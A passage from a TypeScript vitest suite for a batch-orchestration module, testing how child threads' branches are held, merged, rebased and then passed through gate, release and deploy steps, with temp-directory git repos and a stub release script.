          expect(listed, `${done} ${armed} ${step}`).toEqual(armed || step === 'running' ? [] : ['m'])
        }
  })

  it('a batch with no thread left is closed, armed or not; one on another computer alone keeps it open', () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', archived: true })] })
    w.registry.hasBatchChildren = (id) => w.registry.batchChildren(id).length > 0
    expect(w.make().open('m')).toBe(false)
    expect(w.make({ remote: fakeRemote([far('x1')]) }).open('m')).toBe(true)
  })
})

describe('Batches: land', () => {
  it('as they finish: land runs from the first landing with a log line and progress, and the batch stays open', () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a', 'feat-a', ['a: one', 'a: two']))
    const state = b.get('m')
    expect(steps(state).land).toEqual(['running', '1 of 2 landed'])
    expect(state.steps[0].log).toEqual(['feat-a landed'])
    expect(state.steps[0].progress).toEqual({ done: 1, total: 2 })
    expect(state.steps[0].startedAt).toBe(1000)
    expect(state.landed).toEqual(['a'])
    expect(state.pending).toEqual(['b'])
    expect(b.open('m')).toBe(true)
    expect(w.pushes).toHaveLength(1)
  })

  it('answers a private landing check without recording a remote hold', () => {
    const b = world().make()
    b.setRules('m', { land: 'all-at-once' })
    const probe = { masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'check' as const, branch: 'private', target: 'master', subjects: [] }
    expect(b.remoteLanding(probe)).toEqual({ hold: true })
    expect(b.get('m').held).toEqual([])
  })

  it('keeps a thread out of the archive when only its second checkout has commits to land', async () => {
    const root = mkdtempSync(join(tmpdir(), 'batch-shelf-'))
    try {
      const git = (...args: string[]) => execFileSync('git', ['-C', root, '-c', 'user.name=Test', '-c', 'user.email=test@example.invalid', ...args])
      git('init', '-q', '-b', 'main')
      git('commit', '--allow-empty', '-qm', 'base')
      git('checkout', '-qb', 'side')
      git('commit', '--allow-empty', '-qm', 'fix')
      const batch = world().make()
      const first = { linkId: 'a', workspaceId: 'a', projectId: null, sector: 'job', base: '/missing', cwd: '/missing', target: 'main' }
      const thread = meta('a', { scope: 'work', openedRepo: first, openedRepos: [
        { ...first, mode: 'read', branch: null },
        { ...first, linkId: 'b', workspaceId: 'b', base: root, cwd: root, mode: 'write', branch: 'side' }
      ] })
      expect(await batch.branchState(thread)).toBe('ahead')
      git('branch', '-f', 'main', 'side')
      expect(await batch.branchState(thread)).toBe('landed')
    } finally { rmSync(root, { recursive: true, force: true }) }
  })

  it('all at once: merge_branch is held with the text, the branch recorded; as-they-finish holds nothing', () => {
    const w = world()
    const b = w.make()
    const a = w.sessions.get('a')!
    // Asked with nothing recorded (mergeReview.ts: a landing its batch may hold shares no check with others).
    expect(b.wouldHold(a)).toBe(false)
    expect(b.hold(a, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'] })).toBeNull()
    b.setRules('m', { land: 'all-at-once' })
    expect(b.wouldHold(a)).toBe(true)
    expect(b.wouldHold(meta('x'))).toBe(false)
    expect(b.get('m').held).toEqual([])
    const text = b.hold(a, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'] })
    expect(text).toBe('HELD: the batch lands all at once; the master will merge feat-a when every thread is done. Your work is recorded; you are done with it.')
    const state = b.get('m')
    expect(state.held).toEqual(['a'])
    expect(steps(state).land).toEqual(['running', '1 held for the end'])
    expect(state.steps[0].log).toEqual(['feat-a held for the end'])
    expect(() => b.hold(a, { cwd: '/other', branch: 'feat-side', target: 'main', push: true, subjects: [] })).toThrow(/cannot replace/)
    expect(b.hold(meta('x'), { cwd: '/repo', branch: 'x', target: 'master', push: false, subjects: [] })).toBeNull()
  })

  it('a batch that is gone holds nothing: with its master archived, or no longer a master, a thread here and one on another host land now (I R4-S1)', () => {
    for (const gone of [{ archived: true }, { isMaster: false }] as Partial<SessionMeta>[]) {
      const w = world()
      const b = w.make()
      b.setRules('m', { land: 'all-at-once' })
      w.sessions.set('m', { ...w.sessions.get('m')!, ...gone })
      expect(b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'] })).toBeNull()
      expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far work'] })).toEqual({ hold: false })
      expect(b.get('m').held).toEqual([])
    }
  })
})

describe('Batches: the end of the batch', () => {
  it('runs gate, release (pushed), rows the master and wakes it; then the batch is closed', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    // b still queued: nothing runs.
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    expect(w.runs.map((r) => [r.step, r.push ?? false, r.notes])).toEqual([
      ['gate', false, undefined],
      ['release', true, 'T m; a: one; b: two']
    ])
    const state = b.get('m')
    expect(steps(state)).toEqual({
      land: ['passed', '2 of 2 landed'],
      gate: ['passed', 'passed in 1m 12s'],
      release: ['passed', 'release-277 tagged']
    })
    expect(state.finishedAt).toBe(1000)
    expect(state.steps[1].log).toContain('✓ vitest 40s passed')
    expect(state.steps[1].progress).toEqual({ done: 3, total: 3 })
    expect(state.steps[1].startedAt).toBe(1000)
    expect(state.steps[1].endedAt).toBe(1000)
    expect(w.rows.m.filter((e) => e.type === 'notice').map((e) => (e as { kind: string }).kind + ': ' + (e as { message: string }).message)).toEqual([
      'gate: Gate passed on master',
      'gate: Release passed on master',
      'batch: Batch done: 2 of 2 landed, gate passed in 1m 12s, release-277 tagged in 0s'
    ])
    expect(w.reports).toEqual([
      { to: 'm', status: 'done', text: expect.stringContaining('<batch-report>\nThe batch is done: 2 of 2 landed, gate passed in 1m 12s, release-277 tagged in 0s.') }
    ])
    // The batch's outcome is news: the master reads unread.
    expect(w.marks).toEqual(['m'])
    expect(b.open('m')).toBe(false)
    // A second review runs nothing again.
    await b.review('m')
    expect(w.runs).toHaveLength(2)
  })

  it("the release step says what it takes to reach him: release.ts's line on the board and in the report, the box's version handed in", async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) =>
      o.step === 'release'
        ? {
            log: [
              'code-only update: offered to the linked Macs in 12 ms',
              'compared with v1.0.469, the version the feed serves',
              'release-277: needs a full release (Publish): scripts/app-mcp-bridge.mjs changed',
              'the box runs 1.0.1: Update it for the host half',
              'released v277 (tag release-277, package.json 1.0.277) — publish it with: bun run release:publish'
            ].join('\n')
          }
        : {}
    )
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    // The version deploy_watch reads (the fake trigger's) goes to release.ts, which says the box's line.
    expect(w.runs.find((r) => r.step === 'release')?.boxVersion).toBe('1.0.1')
    const said = 'release-277: needs a full release (Publish): scripts/app-mcp-bridge.mjs changed; the box runs 1.0.1: Update it for the host half'
    expect(steps(b.get('m')).release).toEqual(['passed', said])
    expect(w.reports).toEqual([{ to: 'm', status: 'done', text: expect.stringContaining(`gate passed in 1m 12s, ${said} in 0s.`) }])
  })

  it('a release step with no deploy trigger runs release.ts with no box version', async () => {
    const w = world()
    const b = w.make({ deploy: undefined })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    const release = w.runs.find((r) => r.step === 'release')
    expect(release).toBeDefined()
    expect(release?.boxVersion).toBeUndefined()
  })

  it("the release reads the box's version live: a status cached before the link dropped is no answer, and release.ts is told the box said nothing (R17-S4)", async () => {
    // The Mac last read the box at 1.0.473; the link drops and the box updates meanwhile.
    let up = true
    const peer = new PeerDeploy({
      links: () => (up ? [{ id: 'box', name: 'The box' }] : []),
      link: () => (up ? async (method: string) => (method === 'host.deployStatus' ? { phase: 'idle', exit: null, target: null, version: '1.0.473' } : null) : null) as never,
      log: () => {}
    })
    expect((await peer.status()).version).toBe('1.0.473')
    up = false
    // deploy_watch's read still answers from what it last saw.
    expect((await peer.status()).version).toBe('1.0.473')
    const w = world()
    const b = w.make({ deploy: peer as unknown as BatchesDeps['deploy'] })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    const release = w.runs.find((r) => r.step === 'release')
    expect(release).toBeDefined()
    // Asked and not answered: no version, and release.ts does not read one of its own (`--box-version none`).
    expect(release?.boxVersion).toBeNull()
  })

  it('a box that does not answer within five seconds: release.ts is told it said nothing (R17-S4)', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] })
    try {
      const w = world()
      const b = w.make({ deploy: { ...w.deploy, status: () => new Promise<DeployStatus>(() => {}) } as BatchesDeps['deploy'] })
      b.landed(w.landed('a', 'feat-a', ['a: one']))
      w.set('b', { status: 'idle' })
      b.landed(w.landed('b', 'feat-b', ['b: two']))
      const done = b.review('m')
      await vi.advanceTimersByTimeAsync(6000)
      await done
      expect(w.runs.find((r) => r.step === 'release')?.boxVersion).toBeNull()
    } finally {
      vi.useRealTimers()
    }
  })

  it("R21-O1: with a deploy step after the release, the end's release asks no box version (release.ts writes no box line: the batch's own deploy updates the box next); a batch_gate run, which deploys nothing, keeps it", async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    b.landed(w.landed('a', 'feat-a', ['a: one']))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b', 'feat-b', ['b: two']))
    await b.review('m')
    await until(() => w.runs.some((r) => r.step === 'release'))
    expect(w.runs.find((r) => r.step === 'release')!.boxVersion).toBeNull()
    b.dispose()
    // The master's batch_gate under the same rules runs the gate and the release alone: the box line stays.
    const w2 = world()
    const b2 = w2.make()
    b2.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    // One thread landed, the other still at work: the end waits, and the master runs batch_gate himself.
    b2.landed(w2.landed('a', 'feat-a', ['a: one']))
    await b2.gate(w2.sessions.get('m')!)
    await until(() => w2.runs.some((r) => r.step === 'release'))
    expect(w2.runs.find((r) => r.step === 'release')!.boxVersion).toBe('1.0.1')
    b2.dispose()
  })

  it('a release of 60 paragraph-long subjects: the spawn names a notes file, the file holds the bounded notes, and it is removed after', async () => {
    // A fake bun on the real spawn path (runGateStep finds BUN_INSTALL's
    // first): it records its argv and the notes file it was handed.
    const root = mkdtempSync(join(tmpdir(), 'tc-batch-notes-'))
    const tmp = join(root, 'tmp')
    mkdirSync(join(root, 'bin'))
    mkdirSync(tmp)
    const bun = join(root, 'bin', 'bun')
    writeFileSync(
      bun,
      `#!/bin/sh\nif [ "$1" = scripts/release.ts ]; then\n  printf '%s\\n' "$@" > "${root}/argv"\n  cp "$3" "${root}/notes"\n  echo 'released v277 (tag release-277, package.json 1.0.277)'\nelse\n  echo '✓ typecheck 1s'\nfi\n`
    )
    chmodSync(bun, 0o755)
    const env = { ...process.env, BUN_INSTALL: root, TMPDIR: tmp }
    const w = world()
    const subjects = Array.from({ length: 60 }, (_, i) => `Subject ${i} `.padEnd(3_000, 'x') + '\n\nbody that never ships')
    const b = w.make({ runGate: (o) => runGateStep({ ...o, cwd: root, env, stub: null }) })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a', 'feat-a', subjects.slice(0, 30)))
    b.landed(w.landed('b', 'feat-b', subjects.slice(30)))
    const saved = process.env.TMPDIR
    process.env.TMPDIR = tmp
    try {
      await b.review('m')
    } finally {
      if (saved === undefined) delete process.env.TMPDIR
      else process.env.TMPDIR = saved
    }
    expect(steps(b.get('m'))).toMatchObject({ gate: ['passed', expect.any(String)], release: ['passed', 'release-277 tagged'] })
    const argv = readFileSync(join(root, 'argv'), 'utf8').trim().split('\n')
    expect(argv[0]).toBe('scripts/release.ts')
    expect(argv[1]).toBe('--notes-file')
    expect(argv[3]).toBe('--push')
    expect(argv.every((a) => Buffer.byteLength(a) < 4096)).toBe(true)
    const notes = readFileSync(join(root, 'notes'), 'utf8')
    expect(Buffer.byteLength(notes)).toBeLessThanOrEqual(RELEASE_NOTES_MAX)
    expect(notes).toMatch(/^T m; Subject 0 x+; Subject 1 x+;/)
    expect(notes).not.toContain('body that never ships')
    expect(notes).toMatch(/; … and \d+ more$/)
    expect(existsSync(argv[2])).toBe(false)
    expect(readdirSync(tmp)).toEqual([])
    rmSync(root, { recursive: true, force: true })
  })

  it('a list of land alone: nothing run, the master still told', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 2 landed, 1 left out'] })
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
    expect(w.reports[0].text).toContain('The batch is done: 1 of 2 landed, 1 left out.')
    // The done report points at the playbook's chapter for a batch's end.
    expect(w.reports[0].text).toContain('then end your turn. (playbook: ending)\n</batch-report>')
  })

  it('nothing landed (research only): the built-in steps are skipped even when the master wrote them, and a shell step still runs', async () => {
    const w = world({ children: [meta('m'), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research' })] })
    const b = w.make({ shell: sh })
    b.setRules('m', { steps: [S.land, S.gate, S.release, shell('note', 'true')] })
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(steps(b.get('m'))).toMatchObject({ land: ['passed', 'nothing landed'], gate: ['skipped', 'nothing landed'], release: ['skipped', 'nothing landed'], note: ['passed', 'passed in 0s'] })
    expect(b.stated('m')).toBe(true)
  })

  it('a summary or a then alone does not state the steps', async () => {
    const w = world({ children: [meta('m'), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research' })] })
    const b = w.make()
    b.setRules('m', { summary: 'Read the logs.' })
    b.setRules('m', { then: 'archive-children' })
    expect(b.stated('m')).toBe(false)
    b.setRules('m', { steps: [S.land, S.gate] })
    expect(b.stated('m')).toBe(true)
  })

  it('steps nobody wrote, in a project without the gate or release script: skipped with the reason, never red; written steps run', async () => {
    const w = world()
    const b = w.make({ hasScript: () => false })
    b.landed(w.landed('a'))
    b.landed(w.landed('b'))
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(steps(b.get('m'))).toMatchObject({ gate: ['skipped', 'no scripts/gate.ts in this project'], release: ['skipped', 'no scripts/release.ts in this project'] })
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
    const w2 = world()
    const b2 = w2.make({ hasScript: () => false })
    b2.setRules('m', { steps: [S.land, S.gate] })
    b2.landed(w2.landed('a'))
    b2.landed(w2.landed('b'))
    w2.set('b', { status: 'idle' })
    await b2.review('m')
    expect(w2.runs.map((r) => r.step)).toEqual(['gate'])
  })

  it('steps nobody wrote are skipped when no thread can land and nothing landed; a landing the row keeps still gets them, its thread archived or not', async () => {
    const research = [meta('m'), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research' })]
    const w = world({ children: research })
    const b = w.make()
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(steps(b.get('m'))).toEqual({ land: ['passed', 'nothing landed'], gate: ['skipped', 'nothing landed'], release: ['skipped', 'nothing landed'] })
    expect(w.reports[0].text).toContain('The batch is done: nothing landed.')
    expect(b.open('m')).toBe(false)
    // An implementation thread landed and was archived while the research ran: the row keeps the landing, so the steps run.
    const w2 = world({ children: [...research.slice(0, 1), meta('r', { masterId: 'm', createdAt: 2, threadType: 'research', status: 'running' }), meta('a', { masterId: 'm', createdAt: 3 })] })
    const b2 = w2.make()
    b2.landed(w2.landed('a', 'feat-a', ['a: one']))
    w2.set('a', { archived: true })
    w2.set('r', { status: 'idle' })
    await b2.review('m')
    expect(w2.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('children that landed on their own (never through merge_branch) still get the gate and the release; deploy without a release step before it is skipped as needing one', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.deploy] })
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(steps(b.get('m'))).toMatchObject({ land: ['passed', '0 of 2 landed, 2 left out'], gate: ['passed', 'passed in 1m 12s'], deploy: ['skipped', 'needs a release'] })
    expect(w.deploy.requested).toEqual([])
  })

  it('the land step counts only threads with a branch to land: planners never, a chat or research thread once it landed', async () => {
    const w = world({
      children: [
        meta('m'),
        meta('plan', { masterId: 'm', createdAt: 2, threadType: 'planning', status: 'done', planCompletedAt: 5, implementationId: 'a' }),
        meta('a', { masterId: 'm', createdAt: 3, planThreadId: 'plan' }),
        meta('impl', { masterId: 'm', createdAt: 4, status: 'done' }),
        meta('chat', { masterId: 'm', createdAt: 5, threadType: 'chat', status: 'done' }),
        meta('research', { masterId: 'm', createdAt: 6, threadType: 'research', status: 'done' })
      ]
    })
    const b = w.make()
    b.setRules('m', { steps: [S.land] })
    b.landed(w.landed('a'))
    expect(b.get('m').steps[0].detail).toBe('1 of 2 landed')
    b.landed(w.landed('chat'))
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '2 of 3 landed, 1 left out'] })
    expect(b.get('m').steps[0].progress).toEqual({ done: 2, total: 3 })
  })

  it("a Work build is no lander: a Work master's land step counts only what lands a branch", async () => {
    const w = world({
      children: [
        meta('m', { scope: 'work' }),
        meta('job', { masterId: 'm', createdAt: 2, status: 'done', scope: 'work' }),
        meta('code', { masterId: 'm', createdAt: 3, status: 'done', linkFrom: { host: 'h', workspaceId: 'w', by: 'thread' } })
      ]
    })
    const b = w.make()
    b.setRules('m', { steps: [S.land] })
    b.landed(w.landed('code'))
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 1 landed'] })
  })

  it("a job's build that opened a repo to change is a lander, here and on another host; one that only read a repo is not", async () => {
    const repo = { linkId: 'l', workspaceId: 'r', projectId: null, sector: 'job', base: '/r', target: 'main', cwd: '/own', mode: 'write' as const, branch: 'tc/link-job-l' }
    const w = world({
      children: [
        meta('m', { scope: 'work' }),
        meta('job', { masterId: 'm', createdAt: 2, status: 'done', scope: 'work', openedRepos: [repo] }),
        meta('reads', { masterId: 'm', createdAt: 3, status: 'done', scope: 'work', openedRepos: [{ ...repo, mode: 'read', branch: null }] })
      ]
    })
    const b = w.make()
    b.setRules('m', { steps: [S.land] })
    await b.review('m')
    // Before, it read "nothing landed" and the batch ended with the thread's commits unsaid.
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '0 of 1 landed, 1 left out'] })
    const far = { threadType: 'implementation', work: true } as const
    expect(canLand(farFacts(far))).toBe(false)
    expect(canLand(farFacts({ ...far, opensRepo: true }))).toBe(true)
    expect(canLand(farFacts({ ...far, work: false }))).toBe(true)
    // one in a folder that is no repo owes no landing until it opens a repo there
    expect(canLand(farFacts({ ...far, work: false, noBranch: true }))).toBe(false)
    expect(canLand(farFacts({ ...far, work: false, noBranch: true, opensRepo: true }))).toBe(true)
  })

  it('a build in a folder of repos counts as done at rest: the batch ends and counts no landing, until it opened a repo there', async () => {
    const repo = { linkId: 'l', workspaceId: 'r', projectId: null, sector: 'job', base: '/r', target: 'main', cwd: '/own', mode: 'write' as const, branch: 'tc/link-in-l' }
    setPlainFolders((id) => (id === 'in' || id === 'opened' ? '/client' : null))
    try {
      const ends = async (child: string, over: object = {}) => {
        const w = world({ children: [meta('m', {}), meta(child, { masterId: 'm', createdAt: 2, status: 'done', threadType: 'implementation', ...over })] })
        const b = w.make()
        b.setRules('m', { steps: [S.land] })
        await b.review('m')
        return { b, land: steps(b.get('m')).land }
      }
      const { b, land } = await ends('in')
      expect(land).toEqual(['passed', 'nothing landed'])
      expect(b.open('m')).toBe(false)
      expect(b.get('m').done).toEqual(['in'])
      expect(b.owesChecks('m', { id: 'in', threadType: 'implementation' })).toBeNull()
      expect((await ends('opened', { openedRepos: [repo] })).land).toEqual(['passed', '0 of 1 landed, 1 left out'])
    } finally {
      setPlainFolders(null)
    }
  })

  it("a planning child whose plan is complete holds the batch open until its build exists; the build then counts as a child", async () => {
    const w = world({ children: [meta('m'), meta('plan', { masterId: 'm', createdAt: 2, threadType: 'planning', status: 'done', planCompletedAt: 5 })] })
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate] })
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    w.set('plan', { implementationId: 'b' })
    w.sessions.set('b', meta('b', { masterId: 'm', createdAt: 3, planThreadId: 'plan', status: 'running' }))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    w.set('b', { status: 'idle' })
    b.landed(w.landed('b'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 1 landed'], gate: ['passed', 'passed in 1m 12s'] })
    expect(b.open('m')).toBe(false)
  })

  it('all at once: the end merges the commit each hold recorded, and says when the branch has moved past it', async () => {
    const w = world()
    const merged: { branch: string; at?: string }[] = []
    const C0FFEE = 'c0ffee0000000000000000000000000000000000'
    const b = w.make({
      merge: async (_cwd, branch, _target, push, at) => {
        merged.push({ branch, at })
        return { sha: at ?? 'abcdef1234567890', merged: true, pushed: push }
      }
    })
    b.setRules('m', { land: 'all-at-once' })
    // b's branch is where it was held (the world reads every branch at c0ffee); a's has a commit made after its hold.
    b.hold(w.sessions.get('b')!, { cwd: '/repo', branch: 'feat-b', target: 'master', push: true, subjects: ['b: two'], head: C0FFEE })
    b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'], head: 'a11ce00000000000000000000000000000000000' })
    w.set('b', { status: 'idle' })
    await b.review('m')
    // The commit that was reviewed and typechecked merges, never the branch's name.
    expect(merged).toEqual([{ branch: 'feat-b', at: C0FFEE }, { branch: 'feat-a', at: 'a11ce00000000000000000000000000000000000' }])
    expect(w.rows.b.map((e) => (e as { message?: string }).message)).toEqual(['Merged by the batch: feat-b → master at c0ffee0000, pushed'])
    expect(w.rows.a.map((e) => (e as { message?: string }).message)).toEqual(['Merged by the batch: feat-a → master at a11ce00000, pushed. feat-a has commits after it: they were not checked and did not land'])
    expect(b.get('m').steps.find((s) => s.kind === 'land')!.log).toContain('feat-a: only a11ce00000, the commit that was held, merged; later commits were not checked and did not land')
    expect(steps(b.get('m')).land).toEqual(['passed', '2 of 2 landed'])
  })

  it('all at once: a hold with no commit to its name is not merged at the end; its thread lands it again', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { land: 'all-at-once' })
    // A row kept from before every hold recorded the commit that was checked (or sent by a host that does not send it).
    b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'] })
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.merges).toEqual([])
    expect(steps(b.get('m')).land[0]).toBe('failed')
    expect(b.get('m').steps[0].log.join('\n')).toContain('✗ feat-a: it was held without the commit that was checked, so the branch as it stands now may hold work nobody checked; call merge_branch on its thread again')
    expect(w.runs).toHaveLength(0)
    // The thread lands again: this hold names the commit, and the end merges it.
    b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'], head: 'c0ffee0000000000000000000000000000000000' })
    await b.review('m')
    expect(w.merges.map((m) => m.branch)).toEqual(['feat-a'])
  })

  it('keeps an unverifiable private hold but still lands the next branch', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { land: 'all-at-once' })
    const hold = { cwd: '/repo', target: 'master', push: true, subjects: [], head: 'c0ffee0000000000000000000000000000000000' }
    b.hold(w.sessions.get('a')!, { ...hold, branch: 'tc/link-a-grant' })
    b.hold(w.sessions.get('b')!, { ...hold, branch: 'feat-b' })
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(b.get('m').held).toEqual(['a'])
    expect(w.merges.map(m => m.branch)).toEqual(['feat-b'])
    expect(w.reports[0].text).toContain('cannot verify')
  })

  it('all at once: the held branches merge in landing order at the end, then the rest runs; a refused merge fails land and tells the master', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { land: 'all-at-once' })
    b.hold(w.sessions.get('b')!, { cwd: '/repo', branch: 'feat-b', target: 'master', push: true, subjects: ['b: two'], head: 'c0ffee0000000000000000000000000000000000' })
    b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: ['a: one'], head: 'c0ffee0000000000000000000000000000000000' })
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(w.merges.map((m) => m.branch)).toEqual(['feat-b', 'feat-a'])
    const state = b.get('m')
    expect(state.held).toEqual([])
    expect(state.landed).toEqual(['b', 'a'])
    expect(steps(state).land).toEqual(['passed', '2 of 2 landed'])
    expect(w.rows.b.map((e) => (e as { message?: string }).message)).toEqual(['Merged by the batch: feat-b → master at abcdef1234, pushed'])
    expect(w.runs.map((r) => r.notes ?? r.step)).toEqual(['gate', 'T m; b: two; a: one'])
    // The end is the end for what it merged itself: the review it leaves behind runs nothing again.
    await flush()
    await b.review('m')
    expect(w.runs).toHaveLength(2)
    expect(b.open('m')).toBe(false)
    // A branch held from outside the pass still arms the next one.
    b.hold(w.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a2', target: 'master', push: true, subjects: ['a: again'], head: 'c0ffee0000000000000000000000000000000000' })
    expect(b.open('m')).toBe(true)

    const w2 = world()
    const b2 = w2.make()
    b2.setRules('m', { land: 'all-at-once' })
    b2.hold(w2.sessions.get('a')!, { cwd: '/repo', branch: 'feat-a', target: 'master', push: true, subjects: [], head: 'c0ffee0000000000000000000000000000000000' })
    w2.refuseMerge('not a fast-forward')
    w2.set('b', { status: 'idle' })
    await b2.review('m')
    expect(steps(b2.get('m')).land).toEqual(['failed', "The batch's merge of feat-a failed: not a fast-forward. Its thread puts it right as the reason says (a rebase, or its access or link back) and calls merge_branc"])
    expect(w2.runs).toHaveLength(0)
    expect(w2.reports.map((r) => r.status)).toEqual(['failed'])
    expect(b2.get('m').steps[0].log.at(-1)).toBe('✗ feat-a: not a fast-forward')
  })

  it('all at once: every held branch lands on the target as the ones before it left it; one that no longer applies is reported and stays held, and the ones after it still land', async () => {
    const C = (n: number): string => `${n}`.repeat(40)
    const w = world({
      children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 }), meta('c', { masterId: 'm', createdAt: 4 }), meta('d', { masterId: 'm', createdAt: 5 })]
    })
    w.registry.hasCompletedTurn = () => true
    // The target moves with each landing, as a real one does: only the first held commit is a fast-forward.
    let moved = false
    const asked: string[] = []
    const b = w.make({
      revParse: async (_cwd, ref) => ({ 'feat-a': C(1), 'feat-b': 'b'.repeat(40), 'feat-c': C(3), 'feat-d': 'd'.repeat(40) })[ref] ?? C(0),
      landHeld: async (thread, h) => {
        asked.push(`${thread.id} ${h.branch}@${h.head.slice(0, 4)}`)
        if (h.head === C(3)) throw new MergeRefusalFor('rebasing feat-c onto master (aaaaaaaaaa) hit conflicts in x.ts; the branch is as it was. Rebase it by hand, resolve them, and merge again.')
        const rebased = moved
        moved = true
        return { sha: rebased ? h.branch.slice(-1).repeat(40) : h.head, merged: true, pushed: h.push, rebased }
      }
    })
    b.setRules('m', { land: 'all-at-once' })
    for (const [i, id] of ['a', 'b', 'c', 'd'].entries()) b.hold(w.sessions.get(id)!, { cwd: `/wt-${id}`, branch: `feat-${id}`, target: 'master', push: true, subjects: [`${id}: did it`], head: C(i + 1) })
    await b.review('m')
    // Each was tried, in landing order, with the commit its hold named.
    expect(asked).toEqual(['a feat-a@1111', 'b feat-b@2222', 'c feat-c@3333', 'd feat-d@4444'])
    const state = b.get('m')
    expect(state.landed).toEqual(['a', 'b', 'd'])
    // The one that did not apply is still held: nothing of it is lost, and its thread lands it again.
    expect(state.held).toEqual(['c'])
    expect(w.rows.a.map((e) => (e as { message?: string }).message)).toEqual(['Merged by the batch: feat-a → master at 1111111111, pushed'])
    expect(w.rows.b.map((e) => (e as { message?: string }).message)).toEqual(['Merged by the batch: feat-b → master at bbbbbbbbbb, pushed (rebased onto master first)'])
    expect(w.rows.c ?? []).toEqual([])
    expect(state.steps[0].log).toEqual(
      expect.arrayContaining([
        'feat-b was rebased onto master and checked again before it merged, at bbbbbbbbbb',
        '✗ feat-c: rebasing feat-c onto master (aaaaaaaaaa) hit conflicts in x.ts; the branch is as it was. Rebase it by hand, resolve them, and merge again.',
        'feat-d was rebased onto master and checked again before it merged, at dddddddddd'
      ])
    )
    expect(steps(state).land[0]).toBe('failed')
    expect(w.reports).toEqual([{ to: 'm', status: 'failed', text: expect.stringContaining("The batch's merge of feat-c failed: rebasing feat-c onto master (aaaaaaaaaa) hit conflicts in x.ts") }])
    // Nothing is gated or released over a branch left out.
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(false)
    // Its thread rebases by hand and lands again: the new hold arms the end, which lands it and runs the rest.
    b.hold(w.sessions.get('c')!, { cwd: '/wt-c', branch: 'feat-c', target: 'master', push: true, subjects: ['c: did it'], head: C(5) })
    asked.length = 0
    moved = false
    await b.review('m')
    expect(asked).toEqual(['c feat-c@5555'])
    expect(b.get('m').landed).toEqual(['a', 'b', 'd', 'c'])
    expect(b.get('m').held).toEqual([])
    expect(steps(b.get('m')).land).toEqual(['passed', '4 of 4 landed'])
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('all at once: two held branches that do not land are both named to the master, and a merge that may have moved the target ends the pass', async () => {
    const C = (n: number): string => `${n}`.repeat(40)
